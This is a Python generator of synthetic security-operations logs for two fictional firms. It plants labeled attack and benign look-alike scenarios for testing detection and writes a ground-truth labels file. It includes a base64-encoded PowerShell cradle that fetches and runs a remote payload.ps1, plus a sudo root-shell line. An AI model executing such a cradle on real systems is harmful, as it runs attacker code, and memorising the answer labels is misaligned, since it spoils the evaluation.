"""Deterministic synthetic SOC log generator (~20k events, 2 clients, 12 labeled scenarios).

Outputs per client under `--out`:
  - <client>/auth.log       (Linux SSH / sudo / pam syslog lines, local client timezone)
  - <client>/syslog         (Linux cron / systemd / daemon syslog lines, local client timezone)
  - <client>/security.jsonl (Windows Security events 4624, 4625, 4688, 4720, 4732, 1102 in
                             both flat JSON and nested Event.System/EventData JSON shapes, UTC)
  - clients.json            (client/host/source metadata for ingestion; contains NO labels)
  - ip_reputation.csv       (local threat-intel CSV)
  - labels.json             (ground truth for eval/run_eval.py ONLY; never read by the app)
"""

from __future__ import annotations

import argparse
import base64
import csv
import json
import random
from dataclasses import dataclass
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any
from zoneinfo import ZoneInfo

BASE_START_UTC = datetime(2026, 12, 1, 0, 0, 0, tzinfo=UTC)
NUM_DAYS = 7


@dataclass
class PendingRecord:
    ts_utc: datetime
    client: str
    source_file: str
    host: str
    line_text: str
    scenario_id: str | None = None
    event_hint: str | None = None


CLIENTS: dict[str, dict[str, Any]] = {
    "acme_dental": {
        "timezone": "America/New_York",
        "lan_prefix": "10.10.20",
        "linux_host": "gw-acme-01",
        "windows_hosts": ["WS-FIN-01", "WS-RCPT-02"],
        "users": ["m.chen", "s.patel", "l.gomez", "backup_svc", "it_admin"],
        "sources": [
            {"host": "gw-acme-01", "type": "linux_auth", "rel_path": "acme_dental/auth.log"},
            {"host": "gw-acme-01", "type": "linux_syslog", "rel_path": "acme_dental/syslog"},
            {
                "host": "WS-FIN-01",
                "type": "windows_json",
                "rel_path": "acme_dental/security.jsonl",
            },
        ],
    },
    "northstar_legal": {
        "timezone": "America/Chicago",
        "lan_prefix": "10.20.1",
        "linux_host": "gw-ns-01",
        "windows_hosts": ["DC-NS-01", "WS-ADM-01"],
        "users": ["j.miller", "a.brooks", "r.davis", "deploy", "intern", "it_admin"],
        "sources": [
            {"host": "gw-ns-01", "type": "linux_auth", "rel_path": "northstar_legal/auth.log"},
            {"host": "gw-ns-01", "type": "linux_syslog", "rel_path": "northstar_legal/syslog"},
            {
                "host": "DC-NS-01",
                "type": "windows_json",
                "rel_path": "northstar_legal/security.jsonl",
            },
        ],
    },
}

IP_REPUTATION_ROWS = [
    (
        "185.220.101.44",
        "c2_and_bruteforce",
        "local_ti",
        "Known malicious Tor exit / SSH brute-force & payload host",
    ),
    ("45.155.205.91", "credential_stuffing", "local_ti", "External SSH brute-force infrastructure"),
    ("91.240.118.172", "rdp_attacker", "local_ti", "Known RDP brute-force source"),
    ("198.51.100.77", "internet_scanner", "local_ti", "High-volume opportunistic SSH scanner"),
    ("203.0.113.88", "internet_scanner", "local_ti", "Opportunistic RDP port scanner"),
    ("192.0.2.55", "malware_drop", "local_ti", "Historical phishing payload mirror"),
    ("10.0.0.0/8", "private_rfc1918", "internal", "Internal office / VPN private address space"),
]


def _format_syslog_ts(ts_utc: datetime, tz_name: str) -> str:
    local_dt = ts_utc.astimezone(ZoneInfo(tz_name))
    month = local_dt.strftime("%b")
    day = f"{local_dt.day:2d}"
    clock = local_dt.strftime("%H:%M:%S")
    return f"{month} {day} {clock}"


def _format_win_flat(
    ts_utc: datetime,
    host: str,
    event_id: int,
    fields: dict[str, Any],
) -> str:
    payload = {
        "EventID": event_id,
        "TimeCreated": ts_utc.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z",
        "Computer": host,
        "Channel": "Security",
        **fields,
    }
    return json.dumps(payload, separators=(",", ":"))


def _format_win_nested(
    ts_utc: datetime,
    host: str,
    event_id: int,
    fields: dict[str, Any],
) -> str:
    payload = {
        "Event": {
            "System": {
                "EventID": event_id,
                "TimeCreated": {"SystemTime": ts_utc.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"},
                "Computer": host,
                "Channel": "Security",
            },
            "EventData": fields,
        }
    }
    return json.dumps(payload, separators=(",", ":"))


def _win_line(
    rng: random.Random,
    ts_utc: datetime,
    host: str,
    event_id: int,
    fields: dict[str, Any],
    force_shape: str | None = None,
) -> str:
    shape = force_shape or ("nested" if rng.random() < 0.45 else "flat")
    if shape == "nested":
        return _format_win_nested(ts_utc, host, event_id, fields)
    return _format_win_flat(ts_utc, host, event_id, fields)


def _rand_ts(rng: random.Random, day_offset: int | None = None) -> datetime:
    day = day_offset if day_offset is not None else rng.randrange(NUM_DAYS)
    seconds = rng.randrange(86400)
    return BASE_START_UTC + timedelta(days=day, seconds=seconds)


def _generate_background(
    rng: random.Random, client: str, cfg: dict[str, Any]
) -> list[PendingRecord]:
    records: list[PendingRecord] = []
    tz = cfg["timezone"]
    linux_host = cfg["linux_host"]
    lan = cfg["lan_prefix"]
    users = cfg["users"]
    win_hosts = cfg["windows_hosts"]

    # 1. Linux auth.log background (~3,060 events)
    auth_path = f"{client}/auth.log"
    for _ in range(3060):
        ts = _rand_ts(rng)
        ts_str = _format_syslog_ts(ts, tz)
        pid = rng.randint(1200, 29000)
        user = rng.choice([u for u in users if u != "intern"])
        src_ip = f"{lan}.{rng.randint(10, 120)}"
        port = rng.randint(32000, 64000)
        roll = rng.random()
        if roll < 0.55:
            line = (
                f"{ts_str} {linux_host} sshd[{pid}]: "
                f"Accepted publickey for {user} from {src_ip} port {port} ssh2"
            )
        elif roll < 0.72:
            line = (
                f"{ts_str} {linux_host} sshd[{pid}]: "
                f"Disconnected from user {user} {src_ip} port {port}"
            )
        elif roll < 0.85:
            cmd = rng.choice(
                [
                    "/usr/bin/systemctl status ssh",
                    "/usr/bin/journalctl -n 20",
                    "/usr/bin/apt-get update",
                ]
            )
            line = (
                f"{ts_str} {linux_host} sudo:  it_admin : TTY=pts/0 ; "
                f"PWD=/home/it_admin ; USER=root ; COMMAND={cmd}"
            )
        elif roll < 0.94:
            line = (
                f"{ts_str} {linux_host} sshd[{pid}]: "
                f"pam_unix(sshd:session): session opened for user {user}(uid=1001) by (uid=0)"
            )
        else:
            # Occasional benign single password typo from internal LAN
            line = (
                f"{ts_str} {linux_host} sshd[{pid}]: "
                f"Failed password for {user} from {src_ip} port {port} ssh2"
            )
        records.append(PendingRecord(ts, client, auth_path, linux_host, line))

    # 2. Linux syslog background (~3,210 events)
    syslog_path = f"{client}/syslog"
    for _ in range(3210):
        ts = _rand_ts(rng)
        ts_str = _format_syslog_ts(ts, tz)
        pid = rng.randint(400, 18000)
        roll = rng.random()
        if roll < 0.45:
            line = (
                f"{ts_str} {linux_host} CRON[{pid}]: "
                f"(root) CMD (/usr/local/bin/health_ping.sh >/dev/null 2>&1)"
            )
        elif roll < 0.75:
            line = f"{ts_str} {linux_host} systemd[1]: Started Daily apt download activities."
        elif roll < 0.90:
            line = (
                f"{ts_str} {linux_host} systemd-logind[{pid}]: "
                f"New session {rng.randint(10, 999)} of user it_admin."
            )
        else:
            line = f"{ts_str} {linux_host} kernel: [12450.112] TCP: eth0 link status normal"
        records.append(PendingRecord(ts, client, syslog_path, linux_host, line))

    # 3. Windows security.jsonl background (~3,610 events)
    sec_path = f"{client}/security.jsonl"
    benign_procs = [
        (
            "C:\\Windows\\explorer.exe",
            "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            "chrome.exe",
        ),
        (
            "C:\\Windows\\explorer.exe",
            "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
            "OUTLOOK.EXE",
        ),
        (
            "C:\\Windows\\System32\\services.exe",
            "C:\\Windows\\System32\\svchost.exe",
            "svchost.exe -k netsvcs",
        ),
        ("C:\\Windows\\explorer.exe", "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c ipconfig"),
    ]
    for _ in range(3610):
        ts = _rand_ts(rng)
        host = rng.choice(win_hosts)
        user = rng.choice([u for u in users if u not in ("backup_svc", "deploy")])
        src_ip = f"{lan}.{rng.randint(20, 140)}"
        if rng.random() < 0.55:
            logon_type = rng.choice([2, 3])
            fields = {
                "TargetUserName": user,
                "TargetDomainName": client.upper(),
                "LogonType": logon_type,
                "IpAddress": src_ip,
                "IpPort": str(rng.randint(49152, 65000)),
                "WorkstationName": host,
                "LogonProcessName": "NtLmSsp",
            }
            line = _win_line(rng, ts, host, 4624, fields)
        else:
            parent_proc, new_proc, cmdline = rng.choice(benign_procs)
            ppid = rng.randint(1000, 6000)
            pid = rng.randint(6100, 19000)
            fields = {
                "SubjectUserName": user,
                "SubjectDomainName": client.upper(),
                "NewProcessId": hex(pid),
                "ProcessId": hex(ppid),
                "NewProcessName": new_proc,
                "ParentProcessName": parent_proc,
                "CommandLine": cmdline,
            }
            line = _win_line(rng, ts, host, 4688, fields)
        records.append(PendingRecord(ts, client, sec_path, host, line))

    return records


def _plant_scenarios(rng: random.Random) -> tuple[list[PendingRecord], list[dict[str, Any]]]:
    records: list[PendingRecord] = []
    scenarios: list[dict[str, Any]] = []

    def add_scenario(
        sid: str,
        label: str,
        category: str,
        client: str,
        primary_rule: str,
        description: str,
        recs: list[PendingRecord],
    ) -> None:
        records.extend(recs)
        scenarios.append(
            {
                "scenario_id": sid,
                "ground_truth": label,
                "category": category,
                "client": client,
                "primary_rule": primary_rule,
                "description": description,
                "window_start": min(r.ts_utc for r in recs).isoformat(),
                "window_end": max(r.ts_utc for r in recs).isoformat(),
            }
        )

    # S01: External SSH brute force -> success from known-bad IP (acme_dental)
    s01_recs: list[PendingRecord] = []
    t0 = BASE_START_UTC + timedelta(days=1, hours=3, minutes=10)
    bad_ip_1 = "185.220.101.44"
    for i in range(18):
        ts = t0 + timedelta(seconds=i * 11)
        u = ["root", "admin", "ubuntu", "postgres", "backup_svc"][i % 5]
        s01_recs.append(
            PendingRecord(
                ts,
                "acme_dental",
                "acme_dental/auth.log",
                "gw-acme-01",
                f"{_format_syslog_ts(ts, 'America/New_York')} gw-acme-01 sshd[{7100 + i}]: "
                f"Failed password for {'invalid user ' if u in ('admin', 'ubuntu') else ''}{u} "
                f"from {bad_ip_1} port {41000 + i} ssh2",
                scenario_id="S01",
                event_hint="ssh_login_failed",
            )
        )
    ts_succ = t0 + timedelta(minutes=4, seconds=15)
    s01_recs.append(
        PendingRecord(
            ts_succ,
            "acme_dental",
            "acme_dental/auth.log",
            "gw-acme-01",
            f"{_format_syslog_ts(ts_succ, 'America/New_York')} gw-acme-01 sshd[7199]: "
            f"Accepted password for backup_svc from {bad_ip_1} port 41099 ssh2",
            scenario_id="S01",
            event_hint="ssh_login_success",
        )
    )
    add_scenario(
        "S01",
        "malicious",
        "ssh_bruteforce_compromise",
        "acme_dental",
        "ssh_bruteforce_then_success",
        "Known-bad external IP fails SSH 18 times then logs in as backup_svc.",
        s01_recs,
    )

    # S02: Off-hours SSH brute force -> success (northstar_legal)
    s02_recs: list[PendingRecord] = []
    t0 = BASE_START_UTC + timedelta(days=2, hours=2, minutes=10)
    bad_ip_2 = "45.155.205.91"
    for i in range(12):
        ts = t0 + timedelta(seconds=i * 14)
        u = ["root", "deploy", "git", "oracle"][i % 4]
        s02_recs.append(
            PendingRecord(
                ts,
                "northstar_legal",
                "northstar_legal/auth.log",
                "gw-ns-01",
                f"{_format_syslog_ts(ts, 'America/Chicago')} gw-ns-01 sshd[{8200 + i}]: "
                f"Failed password for {u} from {bad_ip_2} port {52000 + i} ssh2",
                scenario_id="S02",
                event_hint="ssh_login_failed",
            )
        )
    ts_succ = t0 + timedelta(minutes=3, seconds=30)
    s02_recs.append(
        PendingRecord(
            ts_succ,
            "northstar_legal",
            "northstar_legal/auth.log",
            "gw-ns-01",
            f"{_format_syslog_ts(ts_succ, 'America/Chicago')} gw-ns-01 sshd[8299]: "
            f"Accepted password for deploy from {bad_ip_2} port 52099 ssh2",
            scenario_id="S02",
            event_hint="ssh_login_success",
        )
    )
    add_scenario(
        "S02",
        "malicious",
        "ssh_bruteforce_compromise",
        "northstar_legal",
        "ssh_bruteforce_then_success",
        "External credential-stuffing IP fails SSH 12 times then succeeds as deploy.",
        s02_recs,
    )

    # S03: RDP brute force (4625) -> Type 10 logon (4624) (acme_dental)
    s03_recs: list[PendingRecord] = []
    t0 = BASE_START_UTC + timedelta(days=3, hours=4, minutes=5)
    bad_ip_3 = "91.240.118.172"
    for i in range(10):
        ts = t0 + timedelta(seconds=i * 15)
        s03_recs.append(
            PendingRecord(
                ts,
                "acme_dental",
                "acme_dental/security.jsonl",
                "WS-FIN-01",
                _win_line(
                    rng,
                    ts,
                    "WS-FIN-01",
                    4625,
                    {
                        "TargetUserName": "fin_mgr",
                        "TargetDomainName": "ACME_DENTAL",
                        "LogonType": 10,
                        "IpAddress": bad_ip_3,
                        "IpPort": str(55000 + i),
                        "Status": "0xc000006d",
                    },
                    force_shape="flat" if i % 2 == 0 else "nested",
                ),
                scenario_id="S03",
                event_hint="windows_logon_failed",
            )
        )
    ts_rdp_ok = t0 + timedelta(minutes=3, seconds=10)
    s03_recs.append(
        PendingRecord(
            ts_rdp_ok,
            "acme_dental",
            "acme_dental/security.jsonl",
            "WS-FIN-01",
            _win_line(
                rng,
                ts_rdp_ok,
                "WS-FIN-01",
                4624,
                {
                    "TargetUserName": "fin_mgr",
                    "TargetDomainName": "ACME_DENTAL",
                    "LogonType": 10,
                    "IpAddress": bad_ip_3,
                    "IpPort": "55099",
                    "WorkstationName": "ATTACKER-RDP",
                },
                force_shape="nested",
            ),
            scenario_id="S03",
            event_hint="windows_logon_success",
        )
    )
    add_scenario(
        "S03",
        "malicious",
        "rdp_bruteforce_compromise",
        "acme_dental",
        "rdp_bruteforce_then_success",
        "External IP triggers 10x 4625 RDP failures then succeeds with 4624 LogonType 10.",
        s03_recs,
    )

    # S04: 3 AM rogue local admin creation by non-IT user (northstar_legal)
    # 03:12 America/Chicago = 09:12 UTC
    t0 = BASE_START_UTC + timedelta(days=4, hours=9, minutes=12)
    s04_recs = [
        PendingRecord(
            t0,
            "northstar_legal",
            "northstar_legal/security.jsonl",
            "DC-NS-01",
            _win_line(
                rng,
                t0,
                "DC-NS-01",
                4720,
                {
                    "SubjectUserName": "j.miller",
                    "SubjectDomainName": "NORTHSTAR_LEGAL",
                    "TargetUserName": "svc_help",
                    "TargetDomainName": "NORTHSTAR_LEGAL",
                },
                force_shape="flat",
            ),
            scenario_id="S04",
            event_hint="windows_user_created",
        ),
        PendingRecord(
            t0 + timedelta(seconds=22),
            "northstar_legal",
            "northstar_legal/security.jsonl",
            "DC-NS-01",
            _win_line(
                rng,
                t0 + timedelta(seconds=22),
                "DC-NS-01",
                4732,
                {
                    "SubjectUserName": "j.miller",
                    "SubjectDomainName": "NORTHSTAR_LEGAL",
                    "MemberName": "CN=svc_help,CN=Users,DC=northstar,DC=local",
                    "TargetUserName": "Administrators",
                    "TargetSid": "S-1-5-32-544",
                },
                force_shape="nested",
            ),
            scenario_id="S04",
            event_hint="windows_group_member_added",
        ),
    ]
    add_scenario(
        "S04",
        "malicious",
        "rogue_admin_creation",
        "northstar_legal",
        "new_local_admin",
        (
            "Non-IT account j.miller creates svc_help (4720) and adds it to "
            "Administrators (4732) at 03:12 local."
        ),
        s04_recs,
    )

    # S05: Office-spawned encoded PowerShell download cradle (acme_dental)
    t0 = BASE_START_UTC + timedelta(days=4, hours=15, minutes=40)
    ps_script = "IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.44/payload.ps1')"
    ps_b64 = base64.b64encode(ps_script.encode("utf-16le")).decode("ascii")
    s05_recs = [
        PendingRecord(
            t0,
            "acme_dental",
            "acme_dental/security.jsonl",
            "WS-RCPT-02",
            _win_line(
                rng,
                t0,
                "WS-RCPT-02",
                4688,
                {
                    "SubjectUserName": "l.gomez",
                    "SubjectDomainName": "ACME_DENTAL",
                    "NewProcessId": "0x1704",
                    "ProcessId": "0x1018",
                    "NewProcessName": (
                        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
                    ),
                    "ParentProcessName": (
                        "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
                    ),
                    "CommandLine": f"powershell.exe -NoP -W Hidden -EncodedCommand {ps_b64}",
                },
                force_shape="flat",
            ),
            scenario_id="S05",
            event_hint="windows_process_create",
        ),
        PendingRecord(
            t0 + timedelta(seconds=3),
            "acme_dental",
            "acme_dental/security.jsonl",
            "WS-RCPT-02",
            _win_line(
                rng,
                t0 + timedelta(seconds=3),
                "WS-RCPT-02",
                4688,
                {
                    "SubjectUserName": "l.gomez",
                    "SubjectDomainName": "ACME_DENTAL",
                    "NewProcessId": "0x1920",
                    "ProcessId": "0x1704",
                    "NewProcessName": "C:\\Windows\\System32\\cmd.exe",
                    "ParentProcessName": (
                        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
                    ),
                    "CommandLine": "cmd.exe /c whoami /all",
                },
                force_shape="nested",
            ),
            scenario_id="S05",
            event_hint="windows_process_create",
        ),
    ]
    add_scenario(
        "S05",
        "malicious",
        "suspicious_powershell",
        "acme_dental",
        "suspicious_powershell",
        "WINWORD.EXE spawns encoded PowerShell download cradle followed by cmd.exe /c whoami.",
        s05_recs,
    )

    # S06: Audit log cleared (1102) on DC-NS-01 (northstar_legal)
    t0 = BASE_START_UTC + timedelta(days=4, hours=9, minutes=18)
    s06_recs = [
        PendingRecord(
            t0,
            "northstar_legal",
            "northstar_legal/security.jsonl",
            "DC-NS-01",
            _win_line(
                rng,
                t0,
                "DC-NS-01",
                1102,
                {
                    "SubjectUserName": "j.miller",
                    "SubjectDomainName": "NORTHSTAR_LEGAL",
                    "SubjectLogonId": "0x3e712",
                },
                force_shape="nested",
            ),
            scenario_id="S06",
            event_hint="windows_audit_log_cleared",
        )
    ]
    add_scenario(
        "S06",
        "malicious",
        "defense_evasion_log_clear",
        "northstar_legal",
        "audit_log_cleared",
        "Windows Security audit log cleared (1102) by j.miller shortly after rogue admin creation.",
        s06_recs,
    )

    # S07: Unusual sudo to root by non-admin user at night (northstar_legal)
    # 01:40 America/Chicago = 07:40 UTC
    t0 = BASE_START_UTC + timedelta(days=5, hours=7, minutes=40)
    s07_recs = [
        PendingRecord(
            t0,
            "northstar_legal",
            "northstar_legal/auth.log",
            "gw-ns-01",
            f"{_format_syslog_ts(t0, 'America/Chicago')} gw-ns-01 sudo:  intern : TTY=pts/2 ; "
            f"PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i",
            scenario_id="S07",
            event_hint="sudo_command",
        )
    ]
    add_scenario(
        "S07",
        "suspicious",
        "unusual_privilege_escalation",
        "northstar_legal",
        "unusual_sudo_root",
        "Non-admin intern executes sudo /bin/bash -i to root from /tmp at 01:40 local time.",
        s07_recs,
    )

    # S08 (Benign look-alike): Employee mistypes SSH password 5x then succeeds from office LAN
    t0 = BASE_START_UTC + timedelta(days=2, hours=14, minutes=20)
    s08_recs: list[PendingRecord] = []
    lan_ip = "10.10.20.45"
    for i in range(5):
        ts = t0 + timedelta(seconds=i * 12)
        s08_recs.append(
            PendingRecord(
                ts,
                "acme_dental",
                "acme_dental/auth.log",
                "gw-acme-01",
                f"{_format_syslog_ts(ts, 'America/New_York')} gw-acme-01 sshd[{9100 + i}]: "
                f"Failed password for m.chen from {lan_ip} port {44000 + i} ssh2",
                scenario_id="S08",
                event_hint="ssh_login_failed",
            )
        )
    ts_ok = t0 + timedelta(minutes=1, seconds=15)
    s08_recs.append(
        PendingRecord(
            ts_ok,
            "acme_dental",
            "acme_dental/auth.log",
            "gw-acme-01",
            f"{_format_syslog_ts(ts_ok, 'America/New_York')} gw-acme-01 sshd[9110]: "
            f"Accepted password for m.chen from {lan_ip} port 44010 ssh2",
            scenario_id="S08",
            event_hint="ssh_login_success",
        )
    )
    add_scenario(
        "S08",
        "benign",
        "lookalike_ssh_typo",
        "acme_dental",
        "ssh_bruteforce_then_success",
        "Benign look-alike: employee m.chen mistypes password 5x then succeeds from office LAN IP.",
        s08_recs,
    )

    # S09 (Benign look-alike): IT admin creates user & adds to Administrators at 10:15 AM local
    # 10:15 America/Chicago = 16:15 UTC
    t0 = BASE_START_UTC + timedelta(days=3, hours=16, minutes=15)
    s09_recs = [
        PendingRecord(
            t0 - timedelta(minutes=2),
            "northstar_legal",
            "northstar_legal/security.jsonl",
            "WS-ADM-01",
            _win_line(
                rng,
                t0 - timedelta(minutes=2),
                "WS-ADM-01",
                4624,
                {
                    "TargetUserName": "it_admin",
                    "TargetDomainName": "NORTHSTAR_LEGAL",
                    "LogonType": 2,
                    "IpAddress": "10.20.1.15",
                    "WorkstationName": "WS-ADM-01",
                },
                force_shape="flat",
            ),
            scenario_id="S09",
            event_hint="windows_logon_success",
        ),
        PendingRecord(
            t0,
            "northstar_legal",
            "northstar_legal/security.jsonl",
            "DC-NS-01",
            _win_line(
                rng,
                t0,
                "DC-NS-01",
                4720,
                {
                    "SubjectUserName": "it_admin",
                    "SubjectDomainName": "NORTHSTAR_LEGAL",
                    "TargetUserName": "temp_it_setup",
                    "TargetDomainName": "NORTHSTAR_LEGAL",
                },
                force_shape="flat",
            ),
            scenario_id="S09",
            event_hint="windows_user_created",
        ),
        PendingRecord(
            t0 + timedelta(seconds=30),
            "northstar_legal",
            "northstar_legal/security.jsonl",
            "DC-NS-01",
            _win_line(
                rng,
                t0 + timedelta(seconds=30),
                "DC-NS-01",
                4732,
                {
                    "SubjectUserName": "it_admin",
                    "SubjectDomainName": "NORTHSTAR_LEGAL",
                    "MemberName": "CN=temp_it_setup,CN=Users,DC=northstar,DC=local",
                    "TargetUserName": "Administrators",
                    "TargetSid": "S-1-5-32-544",
                },
                force_shape="nested",
            ),
            scenario_id="S09",
            event_hint="windows_group_member_added",
        ),
    ]
    add_scenario(
        "S09",
        "benign",
        "lookalike_admin_provisioning",
        "northstar_legal",
        "new_local_admin",
        (
            "Benign look-alike: it_admin creates temp_it_setup at 10:15 AM local "
            "from admin workstation."
        ),
        s09_recs,
    )

    # S10 (Benign look-alike): Admin runs harmless PowerShell script with -ExecutionPolicy Bypass
    t0 = BASE_START_UTC + timedelta(days=5, hours=16, minutes=5)
    s10_recs = [
        PendingRecord(
            t0,
            "acme_dental",
            "acme_dental/security.jsonl",
            "WS-FIN-01",
            _win_line(
                rng,
                t0,
                "WS-FIN-01",
                4688,
                {
                    "SubjectUserName": "it_admin",
                    "SubjectDomainName": "ACME_DENTAL",
                    "NewProcessId": "0x2410",
                    "ProcessId": "0x1100",
                    "NewProcessName": (
                        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
                    ),
                    "ParentProcessName": "C:\\Windows\\explorer.exe",
                    "CommandLine": (
                        "powershell.exe -NoProfile -ExecutionPolicy Bypass "
                        "-File C:\\ProgramData\\IT\\healthcheck.ps1"
                    ),
                },
                force_shape="flat",
            ),
            scenario_id="S10",
            event_hint="windows_process_create",
        )
    ]
    add_scenario(
        "S10",
        "benign",
        "lookalike_admin_powershell",
        "acme_dental",
        "suspicious_powershell",
        "Benign look-alike: it_admin runs signed IT healthcheck.ps1 from explorer.exe.",
        s10_recs,
    )

    # S11 (Benign scanner noise): Internet scanner fails SSH 200x and never succeeds
    t0 = BASE_START_UTC + timedelta(days=5, hours=21, minutes=0)
    scan_ip_1 = "198.51.100.77"
    s11_recs: list[PendingRecord] = []
    for i in range(200):
        ts = t0 + timedelta(seconds=i * 2)
        u = ["root", "admin", "test", "pi", "oracle", "guest"][i % 6]
        s11_recs.append(
            PendingRecord(
                ts,
                "acme_dental",
                "acme_dental/auth.log",
                "gw-acme-01",
                f"{_format_syslog_ts(ts, 'America/New_York')} gw-acme-01 sshd[{15000 + i}]: "
                f"Failed password for invalid user {u} from {scan_ip_1} port {35000 + i} ssh2",
                scenario_id="S11",
                event_hint="ssh_login_failed",
            )
        )
    add_scenario(
        "S11",
        "benign",
        "scanner_noise_ssh",
        "acme_dental",
        "failed_login_spike",
        "Benign scanner noise: external scanner fails SSH 200 times with zero successes.",
        s11_recs,
    )

    # S12 (Benign scanner noise): External RDP scanner fails 4625 40x and never succeeds
    t0 = BASE_START_UTC + timedelta(days=6, hours=11, minutes=30)
    scan_ip_2 = "203.0.113.88"
    s12_recs: list[PendingRecord] = []
    for i in range(40):
        ts = t0 + timedelta(seconds=i * 6)
        s12_recs.append(
            PendingRecord(
                ts,
                "northstar_legal",
                "northstar_legal/security.jsonl",
                "WS-ADM-01",
                _win_line(
                    rng,
                    ts,
                    "WS-ADM-01",
                    4625,
                    {
                        "TargetUserName": ["Administrator", "admin", "guest", "user"][i % 4],
                        "TargetDomainName": "NORTHSTAR_LEGAL",
                        "LogonType": 10,
                        "IpAddress": scan_ip_2,
                        "IpPort": str(61000 + i),
                        "Status": "0xc000006d",
                    },
                    force_shape="flat" if i % 2 == 0 else "nested",
                ),
                scenario_id="S12",
                event_hint="windows_logon_failed",
            )
        )
    add_scenario(
        "S12",
        "benign",
        "scanner_noise_rdp",
        "northstar_legal",
        "failed_login_spike",
        "Benign scanner noise: external scanner fails RDP 4625 40 times with zero successes.",
        s12_recs,
    )

    return records, scenarios


def generate_sample(out_dir: Path, seed: int = 42) -> dict[str, Any]:
    rng = random.Random(seed)
    out_dir.mkdir(parents=True, exist_ok=True)

    all_records: list[PendingRecord] = []
    for client, cfg in CLIENTS.items():
        all_records.extend(_generate_background(rng, client, cfg))

    scenario_records, scenarios_meta = _plant_scenarios(rng)
    all_records.extend(scenario_records)

    by_file: dict[str, list[PendingRecord]] = {}
    for rec in all_records:
        by_file.setdefault(rec.source_file, []).append(rec)

    scenario_lines: dict[str, list[dict[str, Any]]] = {}
    file_counts: dict[str, int] = {}

    # Sort each file chronologically so line numbers match real log order and labels.json.
    for rel_path, recs in sorted(by_file.items()):
        recs.sort(key=lambda r: (r.ts_utc, r.line_text))
        target = out_dir / rel_path
        target.parent.mkdir(parents=True, exist_ok=True)

        lines: list[str] = []
        for idx, rec in enumerate(recs, start=1):
            lines.append(rec.line_text)
            if rec.scenario_id is not None:
                scenario_lines.setdefault(rec.scenario_id, []).append(
                    {
                        "source_file": rel_path,
                        "line_no": idx,
                        "ts_utc": rec.ts_utc.isoformat(),
                        "host": rec.host,
                        "event_hint": rec.event_hint,
                    }
                )
        target.write_text("\n".join(lines) + "\n", encoding="utf-8")
        file_counts[rel_path] = len(lines)

    # Write clients.json (app-readable topology without any ground-truth labels)
    clients_payload = {
        name: {"timezone": cfg["timezone"], "sources": cfg["sources"]}
        for name, cfg in CLIENTS.items()
    }
    (out_dir / "clients.json").write_text(
        json.dumps(clients_payload, indent=2) + "\n", encoding="utf-8"
    )

    # Write ip_reputation.csv
    with (out_dir / "ip_reputation.csv").open("w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(["ip_or_cidr", "category", "source", "note"])
        writer.writerows(IP_REPUTATION_ROWS)

    # Attach exact ground-truth lines to scenarios and write labels.json
    for sc in scenarios_meta:
        sid = sc["scenario_id"]
        sc["evidence_lines"] = scenario_lines.get(sid, [])

    labels_payload = {
        "seed": seed,
        "total_events": sum(file_counts.values()),
        "file_counts": file_counts,
        "scenarios": scenarios_meta,
    }
    (out_dir / "labels.json").write_text(
        json.dumps(labels_payload, indent=2) + "\n", encoding="utf-8"
    )
    return labels_payload


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate synthetic SOC triage logs.")
    parser.add_argument("--out", type=Path, default=Path("sample"), help="Output directory")
    parser.add_argument("--seed", type=int, default=42, help="Deterministic PRNG seed")
    args = parser.parse_args()

    summary = generate_sample(out_dir=args.out, seed=args.seed)
    print(
        f"Generated {summary['total_events']} events across "
        f"{len(summary['file_counts'])} log files and {len(summary['scenarios'])} scenarios "
        f"in {args.out}"
    )


if __name__ == "__main__":
    main()
